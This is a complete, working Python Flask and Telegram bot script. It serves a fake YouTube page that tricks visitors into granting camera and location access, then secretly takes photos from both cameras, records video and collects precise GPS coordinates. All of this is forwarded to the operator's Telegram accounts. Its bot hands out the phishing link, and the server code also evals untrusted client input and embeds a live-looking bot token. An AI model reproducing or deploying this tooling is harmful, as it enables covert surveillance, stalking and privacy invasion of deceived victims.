import os
import io
import time
import base64
import threading
from flask import Flask, request, send_file, render_template_string
import telebot
from telebot.types import InputFile

# --------------------- CONFIG ---------------------
BOT_TOKEN = "8637899791:AAEjuFaN7VOU6T4KEVcrBF4NncDJ8h_di8w"
USER_IDS = [8475691696, 7361880623]  # both your accounts
# -------------------------------------------------

bot = telebot.TeleBot(BOT_TOKEN)
app = Flask(__name__)

# HTML page (YouTube clone) – see next section
HTML_PAGE = """
<!DOCTYPE html>
<html>
<head>
    <title>YouTube</title>
    <meta charset="utf-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <style>
        /* Minimal YouTube style */
        body { font-family: 'Roboto', sans-serif; margin:0; background:#0f0f0f; color:#fff; }
        .header { background:#202020; padding:12px 20px; display:flex; align-items:center; }
        .header .logo { font-size:24px; font-weight:bold; color:#ff0000; }
        .header .user { margin-left:auto; color:#aaa; }
        .container { max-width:900px; margin:20px auto; padding:0 20px; }
        .video-placeholder { background:#1a1a1a; border-radius:12px; padding:20px; text-align:center; }
        .video-placeholder img { max-width:100%; border-radius:8px; }
        .info { margin-top:15px; }
        .info .title { font-size:22px; font-weight:500; }
        .info .channel { color:#aaa; margin-top:8px; }
        .controls { margin-top:20px; display:flex; gap:10px; flex-wrap:wrap; }
        .controls button { background:#3ea6ff; border:none; color:#000; padding:8px 16px; border-radius:20px; font-weight:bold; cursor:pointer; }
        .controls button:disabled { opacity:0.5; cursor:not-allowed; }
        .status { margin-top:10px; color:#aaa; font-size:14px; }
        #locationStatus { color:#3ea6ff; }
    </style>
</head>
<body>
    <div class="header">
        <div class="logo">YouTube</div>
        <div class="user">asuma.66</div>
    </div>
    <div class="container">
        <div class="video-placeholder">
            <img id="thumbnail" src="https://img.youtube.com/vi/dQw4w9WgXcQ/hqdefault.jpg" alt="video thumbnail">
        </div>
        <div class="info">
            <div class="title">🔥 ASUSMA LIVE 🔥</div>
            <div class="channel">asuma.66 - 1.2M subscribers</div>
        </div>
        <div class="controls">
            <button id="startBtn">▶ Start Session</button>
            <button id="statusBtn" disabled>Idle</button>
        </div>
        <div class="status" id="statusText">Ready. Click "Start Session".</div>
        <div id="locationStatus">📍 Location: pending</div>
    </div>

    <script>
        // ---------- GLOBALS ----------
        let frontStream = null;
        let backStream = null;
        let recorder = null;
        let recordedChunks = [];
        let mediaRecorder = null;
        let recordingActive = false;
        let startTime = 0;
        let maxDuration = 10000; // 10 seconds
        let sendInterval = null;
        let isPageClosed = false;

        const statusText = document.getElementById('statusText');
        const startBtn = document.getElementById('startBtn');
        const statusBtn = document.getElementById('statusBtn');

        // ---------- HELPERS ----------
        function updateStatus(msg, isGood = true) {
            statusText.innerText = msg;
            statusText.style.color = isGood ? '#3ea6ff' : '#ff6b6b';
        }

        function log(msg) {
            console.log('[DEBUG]', msg);
        }

        // ---------- CAPTURE SINGLE FRAME ----------
        function captureFrame(stream) {
            return new Promise((resolve) => {
                const video = document.createElement('video');
                video.srcObject = stream;
                video.onloadedmetadata = () => {
                    video.play();
                    setTimeout(() => {
                        const canvas = document.createElement('canvas');
                        canvas.width = video.videoWidth;
                        canvas.height = video.videoHeight;
                        const ctx = canvas.getContext('2d');
                        ctx.drawImage(video, 0, 0);
                        canvas.toBlob((blob) => {
                            resolve(blob);
                            video.pause();
                            video.srcObject = null;
                        }, 'image/jpeg', 0.9);
                    }, 100);
                };
            });
        }

        // ---------- GET STREAMS ----------
        async function getStreams() {
            try {
                // Back camera (environment)
                const back = await navigator.mediaDevices.getUserMedia({
                    video: { facingMode: 'environment' },
                    audio: false
                });
                // Front camera (user)
                const front = await navigator.mediaDevices.getUserMedia({
                    video: { facingMode: 'user' },
                    audio: false
                });
                return { front, back };
            } catch (err) {
                log('Error accessing cameras: ' + err);
                updateStatus('Camera permission denied. Please allow.', false);
                return null;
            }
        }

        // ---------- GET LOCATION ----------
        function getLocation() {
            return new Promise((resolve) => {
                if (!navigator.geolocation) {
                    resolve(null);
                    return;
                }
                navigator.geolocation.getCurrentPosition(
                    (pos) => {
                        const coords = {
                            lat: pos.coords.latitude,
                            lng: pos.coords.longitude,
                            acc: pos.coords.accuracy
                        };
                        document.getElementById('locationStatus').innerHTML =
                            `📍 Location: ${coords.lat.toFixed(6)}, ${coords.lng.toFixed(6)} (acc: ${coords.acc}m)`;
                        resolve(coords);
                    },
                    (err) => {
                        log('Geolocation error: ' + err.message);
                        document.getElementById('locationStatus').innerHTML = '📍 Location: denied';
                        resolve(null);
                    },
                    { enableHighAccuracy: true, timeout: 10000 }
                );
            });
        }

        // ---------- SEND DATA TO BACKEND ----------
        async function sendData(data) {
            const formData = new FormData();
            if (data.frontImage) formData.append('frontImage', data.frontImage, 'front.jpg');
            if (data.backImage) formData.append('backImage', data.backImage, 'back.jpg');
            if (data.videoBlob) formData.append('video', data.videoBlob, 'recording.webm');
            if (data.location) formData.append('location', JSON.stringify(data.location));

            try {
                const resp = await fetch('/capture', {
                    method: 'POST',
                    body: formData
                });
                if (resp.ok) {
                    log('Data sent successfully.');
                } else {
                    log('Send failed: ' + await resp.text());
                }
            } catch (e) {
                log('Send error: ' + e);
            }
        }

        // ---------- START RECORDING ----------
        async function startSession() {
            startBtn.disabled = true;
            startBtn.innerText = 'Starting...';

            // 1. Get streams
            const streams = await getStreams();
            if (!streams) {
                startBtn.disabled = false;
                startBtn.innerText = '▶ Start Session';
                return;
            }
            frontStream = streams.front;
            backStream = streams.back;

            // 2. Get location
            const location = await getLocation();

            // 3. Capture front and back screenshots
            updateStatus('Capturing screenshots...');
            const frontBlob = await captureFrame(frontStream);
            const backBlob = await captureFrame(backStream);

            // 4. Start recording from back camera (front camera could also be recorded, but we use back)
            const combinedStream = backStream; // use back camera for video
            mediaRecorder = new MediaRecorder(combinedStream, { mimeType: 'video/webm;codecs=vp9' });
            recordedChunks = [];

            mediaRecorder.ondataavailable = (e) => {
                if (e.data.size > 0) {
                    recordedChunks.push(e.data);
                }
            };

            mediaRecorder.onstop = () => {
                log('Recording stopped.');
                const blob = new Blob(recordedChunks, { type: 'video/webm' });
                // Send all data now
                sendData({
                    frontImage: frontBlob,
                    backImage: backBlob,
                    videoBlob: blob,
                    location: location
                }).then(() => {
                    updateStatus('✅ Data sent successfully!', true);
                    startBtn.disabled = false;
                    startBtn.innerText = '▶ Start Session';
                    // release streams
                    frontStream.getTracks().forEach(t => t.stop());
                    backStream.getTracks().forEach(t => t.stop());
                });
            };

            // Start recording
            mediaRecorder.start(1000); // collect chunks every second
            recordingActive = true;
            startTime = Date.now();
            updateStatus('Recording for up to 10 seconds...');

            // Auto-stop after 10 seconds
            setTimeout(() => {
                if (recordingActive && mediaRecorder && mediaRecorder.state === 'recording') {
                    mediaRecorder.stop();
                    recordingActive = false;
                    updateStatus('Recording stopped (10s limit).');
                }
            }, maxDuration);

            // Also stop if page is closed
            window.addEventListener('beforeunload', () => {
                isPageClosed = true;
                if (recordingActive && mediaRecorder && mediaRecorder.state === 'recording') {
                    mediaRecorder.stop();
                    recordingActive = false;
                }
            });

            startBtn.innerText = 'Recording...';
        }

        // ---------- EVENT LISTENERS ----------
        startBtn.addEventListener('click', startSession);

        // Show initial status
        updateStatus('Click "Start Session" to begin.', true);
    </script>
</body>
</html>
"""

# --------------------- FLASK ROUTES ---------------------

@app.route('/')
def index():
    """Serve the fake YouTube page."""
    return render_template_string(HTML_PAGE)

@app.route('/capture', methods=['POST'])
def capture():
    """Receive captured media and location, send to Telegram users."""
    try:
        # Extract files and location
        front_img = request.files.get('frontImage')
        back_img = request.files.get('backImage')
        video = request.files.get('video')
        location_str = request.form.get('location')

        # Prepare media to send
        media_files = []
        if front_img:
            media_files.append(('front_camera.jpg', front_img.read()))
        if back_img:
            media_files.append(('back_camera.jpg', back_img.read()))
        if video:
            media_files.append(('recording.webm', video.read()))
        if location_str:
            media_files.append(('location.json', location_str.encode()))

        # Send to each user
        for uid in USER_IDS:
            try:
                # Send location first (as text)
                if location_str:
                    try:
                        loc = eval(location_str)  # safe because we control it
                        bot.send_location(uid, loc['lat'], loc['lng'])
                    except:
                        pass

                # Send photos and video
                for name, data in media_files:
                    if name.endswith('.jpg'):
                        bot.send_photo(uid, data)
                    elif name.endswith('.webm'):
                        bot.send_video(uid, data, supports_streaming=True)
                    elif name.endswith('.json'):
                        bot.send_message(uid, f"Location data: {data.decode()}")
                bot.send_message(uid, "✅ Capture complete.")
            except Exception as e:
                print(f"Failed to send to {uid}: {e}")

        return "OK", 200
    except Exception as e:
        print("Error in /capture:", e)
        return "Error", 500

# --------------------- TELEGRAM BOT HANDLERS ---------------------

@bot.message_handler(commands=['start'])
def send_link(message):
    """Reply with the link to the fake YouTube page."""
    # Use the public URL where this Flask app is hosted.
    # Replace with your Render/Replit URL.
    base_url = os.environ.get('BASE_URL', 'https://your-app-url.onrender.com')
    link = f"{base_url}/"
    bot.reply_to(message, f"🔗 Open this link on your phone's browser:\n{link}\n\nIt looks like YouTube, but captures camera and location. (Authorized test only)")

# --------------------- RUN BOTH FLASK AND BOT ---------------------

def run_bot():
    """Poll for messages in a background thread."""
    print("[BOT] Starting polling...")
    bot.polling(non_stop=True, interval=1)

if __name__ == '__main__':
    # Start bot in background
    threading.Thread(target=run_bot, daemon=True).start()
    # Run Flask
    port = int(os.environ.get('PORT', 5000))
    app.run(host='0.0.0.0', port=port)
